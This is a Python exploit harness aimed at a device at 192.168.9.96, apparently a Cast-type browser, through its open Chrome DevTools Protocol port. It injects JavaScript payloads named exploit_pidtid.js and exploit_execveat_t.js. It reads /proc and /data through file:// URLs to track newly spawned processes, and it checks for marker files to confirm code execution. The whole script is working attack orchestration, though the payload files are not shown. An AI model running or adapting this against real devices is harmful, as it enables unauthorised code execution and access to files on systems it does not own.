import subprocess, re, time, json
def run(cmd, timeout=20):
    try: return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_alive(): return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json", 3)
def relaunch():
    run('timeout 20 python3 /tmp/cast_relaunch.py >/dev/null 2>&1', 21)
    for _ in range(10):
        time.sleep(1)
        if cdp_alive(): return True
    return False
def list_dir(url, wait=2500):
    out=run(f"timeout 15 node /tmp/list_dir.mjs '{url}' {wait}", 16)
    try: return json.loads(out.strip().splitlines()[-1]).get('names',[])
    except Exception: return []
def evalpid():
    out=run('timeout 5 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"', 6)
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
if not cdp_alive(): relaunch()
prev=set(int(n) for n in list_dir('file:///proc/') if n.isdigit())
P=evalpid()
print('P', P, 'prev_n', len(prev), 'prev_max', max(prev) if prev else None)
t0=time.time()
run('timeout 4 node work/cdp_eval.mjs "$(cat /tmp/exploit_execveat_t.js)" >/dev/null 2>&1', 5)
print('exploit sent t', round(time.time()-t0,2), 'cdp', cdp_alive())
time.sleep(1)
if not cdp_alive():
    print('relaunch', relaunch(), round(time.time()-t0,2))
pids=set(int(n) for n in list_dir('file:///proc/') if n.isdigit())
new=sorted(pids-prev)
print('new count', len(new), 't', round(time.time()-t0,2))
blocks=[]
if new:
    s=p=new[0]
    for x in new[1:]:
        if x-p<=3: p=x
        else: blocks.append((s,p)); s=p=x
    blocks.append((s,p))
blocks.sort(key=lambda b:b[1]-b[0], reverse=True)
print('blocks', blocks[:5])
if blocks:
    G,E=blocks[0]
    print('G',G,'E',E,'W',E-G+1,'P in window',G<=P<=E)
time.sleep(max(0, 35-(time.time()-t0)))
if not cdp_alive(): relaunch()
dnames=list_dir('file:///data/')
print('t-pid', [n for n in dnames if n.startswith('t-pid-')])
